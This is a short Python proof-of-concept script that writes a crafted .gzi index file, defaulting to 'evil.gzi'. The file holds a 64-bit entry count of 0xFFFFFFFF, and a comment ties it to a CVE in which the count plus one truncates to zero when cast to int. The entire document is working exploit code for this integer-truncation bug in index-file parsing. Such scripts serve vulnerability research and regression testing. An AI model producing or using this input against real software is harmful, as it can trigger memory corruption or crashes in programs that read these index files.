#!/usr/bin/env python3
"""Generate a crafted .gzi whose entry count truncates noffs (int) to 0."""
import struct, sys
# CVE-2026-116742: x = 0xFFFFFFFF -> x+1 = 0x100000000 -> (int) -> 0
x = 0xFFFFFFFF
data = struct.pack("<Q", x)   # hread_uint64 expects little-endian
open(sys.argv[1] if len(sys.argv)>1 else "evil.gzi","wb").write(data)
print("wrote gzi with uint64 count =", hex(x), "bytes:", len(data))
